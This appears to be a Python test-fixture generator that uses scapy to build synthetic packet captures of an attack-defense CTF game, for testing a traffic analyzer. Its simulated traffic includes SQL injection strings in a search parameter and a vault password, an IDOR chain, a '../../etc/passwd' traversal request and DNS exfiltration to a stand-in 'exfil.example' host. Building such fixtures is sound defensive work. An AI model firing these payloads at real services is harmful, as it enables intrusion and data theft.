import gzip
import random
import sys

from scapy.all import DNS, DNSQR, DNSRR, ICMP, IP, TCP, UDP, Ether, wrpcap

random.seed(1337)


class Conn:
    def __init__(self, packets, client, cport, server, sport, t, ttl=64, win=64240,
                 opts=None, server_ttl=64):
        self.p = packets
        self.c, self.cp, self.s, self.sp = client, cport, server, sport
        self.t = t
        self.ttl, self.sttl, self.win = ttl, server_ttl, win
        self.opts = opts or [("MSS", 1460), ("SAckOK", b""), ("Timestamp", (1, 0)), ("NOP", None), ("WScale", 7)]
        self.cseq = random.randint(0, 2**32 - 1)
        self.sseq = random.randint(0, 2**32 - 1)

    def _pkt(self, to_server, flags, seq, ack, payload=b"", opts=None):
        if to_server:
            ip = IP(src=self.c, dst=self.s, ttl=self.ttl, flags="DF")
            tcp = TCP(sport=self.cp, dport=self.sp, flags=flags, seq=seq, ack=ack, window=self.win, options=opts or [])
        else:
            ip = IP(src=self.s, dst=self.c, ttl=self.sttl, flags="DF")
            tcp = TCP(sport=self.sp, dport=self.cp, flags=flags, seq=seq, ack=ack, window=65160, options=opts or [])
        pkt = Ether(src="02:00:00:00:00:01", dst="02:00:00:00:00:02") / ip / tcp / payload
        pkt.time = self.t
        self.t += 0.0005
        return pkt

    def handshake(self):
        self.p.append(self._pkt(True, "S", self.cseq, 0, opts=self.opts))
        self.cseq = (self.cseq + 1) % 2**32
        self.p.append(self._pkt(False, "SA", self.sseq, self.cseq, opts=[("MSS", 1460), ("SAckOK", b""), ("WScale", 7)]))
        self.sseq = (self.sseq + 1) % 2**32
        self.p.append(self._pkt(True, "A", self.cseq, self.sseq))
        return self

    def send(self, to_server, data, mss=1400, reorder=False, retransmit=False):
        seq = self.cseq if to_server else self.sseq
        ack = self.sseq if to_server else self.cseq
        segs = []
        for i in range(0, len(data), mss):
            part = data[i:i + mss]
            segs.append(self._pkt(to_server, "PA", (seq + i) % 2**32, ack, part))
        if reorder and len(segs) > 1:
            segs[0], segs[1] = segs[1], segs[0]
        if retransmit and segs:
            segs.append(segs[0].copy())
        self.p.extend(segs)
        if to_server:
            self.cseq = (self.cseq + len(data)) % 2**32
        else:
            self.sseq = (self.sseq + len(data)) % 2**32
        self.p.append(self._pkt(not to_server, "A", ack, (seq + len(data)) % 2**32))
        self.t += 0.01
        return self

    def close(self):
        self.p.append(self._pkt(True, "FA", self.cseq, self.sseq))
        self.p.append(self._pkt(False, "FA", self.sseq, (self.cseq + 1) % 2**32))
        self.p.append(self._pkt(True, "A", (self.cseq + 1) % 2**32, (self.sseq + 1) % 2**32))
        return self


def http_response(body, status="200 OK", gzip_it=False, chunked=False, extra=""):
    headers = f"HTTP/1.1 {status}\r\nServer: nginx\r\nContent-Type: text/html\r\n{extra}"
    if gzip_it:
        body = gzip.compress(body)
        headers += "Content-Encoding: gzip\r\n"
    if chunked:
        mid = len(body) // 2
        chunks = b"".join(f"{len(c):x}\r\n".encode() + c + b"\r\n" for c in (body[:mid], body[mid:]) if c)
        return (headers + "Transfer-Encoding: chunked\r\n\r\n").encode() + chunks + b"0\r\n\r\n"
    return (headers + f"Content-Length: {len(body)}\r\n\r\n").encode() + body


def http_request(method, path, body=b"", host="10.60.1.2:8080", headers=None):
    lines = [f"{method} {path} HTTP/1.1", f"Host: {host}"]
    lines += headers or []
    if body:
        lines += ["Content-Type: application/x-www-form-urlencoded", f"Content-Length: {len(body)}"]
    return ("\r\n".join(lines) + "\r\n\r\n").encode() + body


def stage1(path):
    p = []
    t = 1_765_000_000.0
    c = Conn(p, "10.10.10.5", 41000, "10.60.1.2", 8080, t).handshake()
    c.send(True, b"GET /notes HTTP/1.1\r\nHost: 10.60.1.2:8080\r\nUser-Agent: python-requests/2.31.0\r\nAccept: */*\r\n\r\n")
    c.send(False, http_response(b"<ul><li>note 1</li></ul>"))
    c.send(True, http_request("POST", "/notes", b"text=TEAM001_AAAAAAAAAAAAAAAAAAAAA="))
    noise = bytes(random.choice(b"abcdefghijklmnopqrstuvwxyz0123456789") for _ in range(4000))
    c.send(False, http_response(noise + b" saved", gzip_it=True), reorder=True, retransmit=True)
    c.send(True, b"GET /notes/7 HTTP/1.1\r\nHost: 10.60.1.2:8080\r\n\r\n")
    c.send(False, http_response(b"secret: TEAM001_AAAAAAAAAAAAAAAAAAAAA=", chunked=True))
    c.close()

    c = Conn(p, "10.60.5.2", 52000, "10.60.1.2", 31337, c.t + 1, ttl=61).handshake()
    c.send(False, b"Welcome to vault\n> ")
    c.send(True, b"get 1\n")
    c.send(False, b"\x00\x01binary\xffTEAM001_BBBBBBBBBBBBBBBBBBBBB=\n> ")
    c.close()

    dns_q = Ether() / IP(src="10.60.1.2", dst="10.60.0.1", ttl=64) / UDP(sport=53000, dport=53) / DNS(id=7, rd=1, qd=DNSQR(qname="jury.ctf"))
    dns_q.time = c.t + 0.5
    dns_r = Ether() / IP(src="10.60.0.1", dst="10.60.1.2", ttl=64) / UDP(sport=53, dport=53000) / DNS(id=7, qr=1, qd=DNSQR(qname="jury.ctf"), an=DNSRR(rrname="jury.ctf", rdata="10.10.10.1"))
    dns_r.time = c.t + 0.51
    ping = Ether() / IP(src="10.60.5.2", dst="10.60.1.2", ttl=61) / ICMP() / b"ping"
    ping.time = c.t + 0.6
    p += [dns_q, dns_r, ping]
    wrpcap(path, p)


# ---- Демо-игра Attack-Defense для этапа 2 (команда: python tools/gen_demo.py game) ----
#
# Сценарий: наш сервис 10.60.1.2 — веб-приложение «заметки» на порту 8080 и текстовый сервис vault
# на порту 31337. В дампе tests/data/game.pcap:
#   * 5 раундов проверяющей системы (чекера), по одному в минуту; с четвёртого раунда чекер
#     приходит с другого IP-адреса (10.10.10.1 -> 10.10.10.7);
#   * атакующий 10.60.5.2: цепочка IDOR (чтение чужих заметок) и атака на vault;
#   * атакующий 10.60.6.2: SQL-инъекция в поиске;
#   * сканер 10.60.7.2: перебор путей, один из них с обходом каталога;
#   * вывоз данных через DNS с самого сервиса.
# Всего 19 соединений и 13 ответов с флагом (9 чтений чекером, 4 кражи).
#
# Сетевые «почерки»: порядок TCP-опций в SYN, TTL и размер окна у чекера и у двух атакующих разные —
# по ним их можно различать, даже когда User-Agent одинаковый (python-requests). У сканера опции как
# у чекера, но другой TTL и другие HTTP-заголовки. С этапа 3 у второго атакующего свой почерк (curl,
# TTL 59, окно 64240): иначе два атакующих имели бы одинаковый отпечаток и анализатор цепочек
# склеил бы их в одного участника.
SERVICE = "10.60.1.2"
CHECKER_OPTS = [("MSS", 1460), ("SAckOK", b""), ("Timestamp", (1, 0)), ("NOP", None), ("WScale", 7)]
CHECKER_HEADERS = ["User-Agent: python-requests/2.31.0", "Accept-Encoding: gzip, deflate", "Accept: */*", "Connection: keep-alive"]
ATTACKER_OPTS = [("MSS", 1380), ("NOP", None), ("WScale", 8), ("SAckOK", b""), ("Timestamp", (7, 0))]


# Флаг в формате по умолчанию: 31 символ [A-Z0-9] и «=».
def flag():
    return "".join(random.choice("ABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789") for _ in range(31)) + "="


# HTTP-запрос к сервису: необязательные заголовки клиента, cookie и тело.
def req(method, path, body=b"", headers=None, cookie=None, ctype="application/x-www-form-urlencoded"):
    lines = [f"{method} {path} HTTP/1.1", f"Host: {SERVICE}:8080"] + (headers or [])
    if cookie:
        lines.append(f"Cookie: {cookie}")
    if body:
        lines += [f"Content-Type: {ctype}", f"Content-Length: {len(body)}"]
    return ("\r\n".join(lines) + "\r\n\r\n").encode() + body


# HTTP-ответ сервиса; cookie — выдать сессию через Set-Cookie.
def resp(body, status="200 OK", cookie=None, ctype="application/json"):
    head = f"HTTP/1.1 {status}\r\nServer: werkzeug\r\nContent-Type: {ctype}\r\n"
    if cookie:
        head += f"Set-Cookie: session={cookie}; Path=/; HttpOnly\r\n"
    return (head + f"Content-Length: {len(body)}\r\n\r\n").encode() + body


# TCP-соединение (класс Conn из первой части файла) с HTTP keep-alive поверх: каждый call() — один
# запрос и готовый ответ на него.
class Http:
    def __init__(self, p, ip, port, t, ttl, win, opts, headers):
        self.conn = Conn(p, ip, port, SERVICE, 8080, t, ttl=ttl, win=win, opts=opts).handshake()
        self.headers = headers

    def call(self, method, path, response, body=b"", cookie=None, ctype="application/x-www-form-urlencoded"):
        self.conn.send(True, req(method, path, body, self.headers, cookie, ctype))
        self.conn.send(False, response)
        return self

    def close(self):
        self.conn.close()
        return self.conn.t


# Чекер кладёт флаг: регистрация, вход (получает cookie), создание заметки с флагом. Флаг идёт В
# ЗАПРОСЕ — утечкой это не считается.
def checker(p, ip, port, t, user, note_flag, note_id):
    c = Http(p, ip, port, t, 62, 64240, CHECKER_OPTS, CHECKER_HEADERS)
    sid = f"{random.getrandbits(64):016x}"
    c.call("POST", "/register", resp(b'{"ok":true}'), f"login={user}&password=pw{user}".encode())
    c.call("POST", "/login", resp(b'{"ok":true}', cookie=sid), f"login={user}&password=pw{user}".encode())
    c.call("POST", "/api/notes", resp(f'{{"id":{note_id}}}'.encode()), f"text={note_flag}".encode(), cookie=f"session={sid}")
    return c.close()


# Чекер проверяет флаг: вход и чтение своей заметки. Флаг идёт В ОТВЕТЕ — для анализатора это
# выглядит так же, как кража (отличает чекер этап 3 — по отпечатку, см. crates/profile).
def checker_get(p, ip, port, t, user, note_flag, note_id):
    c = Http(p, ip, port, t, 62, 64240, CHECKER_OPTS, CHECKER_HEADERS)
    sid = f"{random.getrandbits(64):016x}"
    c.call("POST", "/login", resp(b'{"ok":true}', cookie=sid), f"login={user}&password=pw{user}".encode())
    c.call("GET", f"/api/notes/{note_id}", resp(f'{{"id":{note_id},"text":"{note_flag}"}}'.encode()), cookie=f"session={sid}")
    return c.close()


# Сборка всей игры. Фиксированное зерно генератора случайных чисел: файл получается одинаковым при
# каждом запуске, и тесты могут рассчитывать на точные числа.
def game(path):
    random.seed(2026)
    p = []
    t0 = 1_765_000_000.0
    notes = {}
    attacker_headers = ["User-Agent: python-requests/2.31.0", "Accept: */*"]
    browser = ["user-agent: Mozilla/5.0 (X11; Linux x86_64)", "accept: text/html", "accept-language: en-US"]

    # Пять раундов чекера. В каждом: положить флаг (+1 с), прочитать его (+20 с) и, начиная со
    # второго раунда, проверить флаг прошлого раунда в сервисе vault (+25 с).
    for rnd in range(5):
        t = t0 + rnd * 60
        # Смена адреса чекера с четвёртого раунда: по одному IP его не узнать.
        checker_ip = "10.10.10.1" if rnd < 3 else "10.10.10.7"
        user = f"u{random.getrandbits(32):08x}"
        note_id = 100 + rnd
        notes[note_id] = flag()
        checker(p, checker_ip, 40000 + rnd * 10, t + 1, user, notes[note_id], note_id)
        checker_get(p, checker_ip, 40001 + rnd * 10, t + 20, user, notes[note_id], note_id)
        if rnd >= 1:
            prev = 100 + rnd - 1
            v = Conn(p, checker_ip, 40002 + rnd * 10, SERVICE, 31337, t + 25, ttl=62, opts=CHECKER_OPTS).handshake()
            v.send(False, b"vault> ").send(True, f"get {prev} pw{prev}\n".encode())
            v.send(False, f"{notes[prev]}\nvault> ".encode()).close()

    t = t0 + 150
    # Атакующий 1 — IDOR (доступ к чужим объектам по идентификатору). Регистрируется, входит,
    # получает cookie; запрашивает список заметок (`owner=*`) и из JSON-ответа узнаёт чужие id;
    # затем с той же cookie читает заметки 101 и 102 — в ответах чужие флаги. Каждый запрос по
    # отдельности выглядит обычным: атаку выдаёт только цепочка и флаги в ответах.
    a = Http(p, "10.60.5.2", 51000, t, 61, 29200, ATTACKER_OPTS, attacker_headers)
    sid = "a1b2c3d4e5f60718"
    a.call("POST", "/register", resp(b'{"ok":true}'), b"login=hax0r&password=hax0r")
    a.call("POST", "/login", resp(b'{"ok":true}', cookie=sid), b"login=hax0r&password=hax0r")
    listing = ",".join(f'{{"id":{i},"owner":"u"}}' for i in sorted(notes)[:3])
    a.call("GET", "/api/notes?owner=*", resp(f"[{listing}]".encode()), cookie=f"session={sid}")
    a.call("GET", "/api/notes/101", resp(f'{{"id":101,"text":"{notes[101]}"}}'.encode()), cookie=f"session={sid}")
    a.call("GET", "/api/notes/102", resp(f'{{"id":102,"text":"{notes[102]}"}}'.encode()), cookie=f"session={sid}")
    a.close()

    t = t0 + 210
    # Атакующий 2 — SQL-инъекция в параметре поиска (`x' union select text,1 from notes--`,
    # URL-кодированная); в ответе флаг четвёртого раунда. Этап 3: у него свой почерк — curl, TTL 59,
    # окно 64240 (раньше он использовал те же заголовки, что и первый атакующий).
    s = Http(p, "10.60.6.2", 52000, t, 59, 64240, ATTACKER_OPTS, ["User-Agent: curl/8.5.0", "Accept: */*"])
    q = "q=x%27%20union%20select%20text,1%20from%20notes--"
    s.call("GET", f"/search?{q}", resp(f'[{{"text":"{notes[103]}"}}]'.encode()))
    s.close()

    t = t0 + 230
    # Сканер: восемь запросов к несуществующим путям с «браузерными» заголовками в нижнем регистре,
    # все ответы 404; последний путь содержит `../../etc/passwd` (обход каталога).
    x = Http(p, "10.60.7.2", 53000, t, 60, 64240, CHECKER_OPTS, browser)
    for word in ["admin", "backup", ".git/HEAD", "config", "debug", "flag", "api/v2", "static/../../etc/passwd"]:
        x.call("GET", f"/{word}", resp(b"not found", status="404 Not Found", ctype="text/html"))
    x.close()

    t = t0 + 240
    # Атакующий 1 снова: атака на текстовый сервис vault (не HTTP) — инъекция в пароль (`x' or
    # '1'='1`), в ответе флаг.
    v = Conn(p, "10.60.5.2", 51500, SERVICE, 31337, t, ttl=61, win=29200, opts=ATTACKER_OPTS).handshake()
    v.send(False, b"vault> ").send(True, b"get 103 x' or '1'='1\n")
    v.send(False, f"{notes[103]}\nvault> ".encode()).close()

    t = t0 + 250
    # Вывоз данных через DNS: сам сервис отправляет запрос с длинной случайной меткой (50 символов)
    # — как при туннелировании украденного в именах DNS.
    lbl = "".join(random.choice("abcdefghijklmnopqrstuvwxyz0123456789") for _ in range(50))
    dq = Ether() / IP(src=SERVICE, dst="10.60.0.1") / UDP(sport=53001, dport=53) / DNS(id=9, rd=1, qd=DNSQR(qname=f"{lbl}.exfil.example"))
    dq.time = t
    p.append(dq)

    # Пакеты всех соединений перемешиваются по времени, как в настоящем дампе; в конце печатаются
    # флаги по номерам заметок — для сверки с выводом анализатора.
    p.sort(key=lambda x: float(x.time))
    wrpcap(path, p)
    for note_id, f in sorted(notes.items()):
        print(note_id, f)


if __name__ == "__main__":
    # `game [путь]` — сгенерировать демо-игру; иначе — дамп этапа 1.
    args = sys.argv[1:]
    if args and args[0] == "game":
        game(args[1] if len(args) > 1 else "tests/data/game.pcap")
    else:
        stage1(args[-1] if args else "tests/data/stage1.pcap")
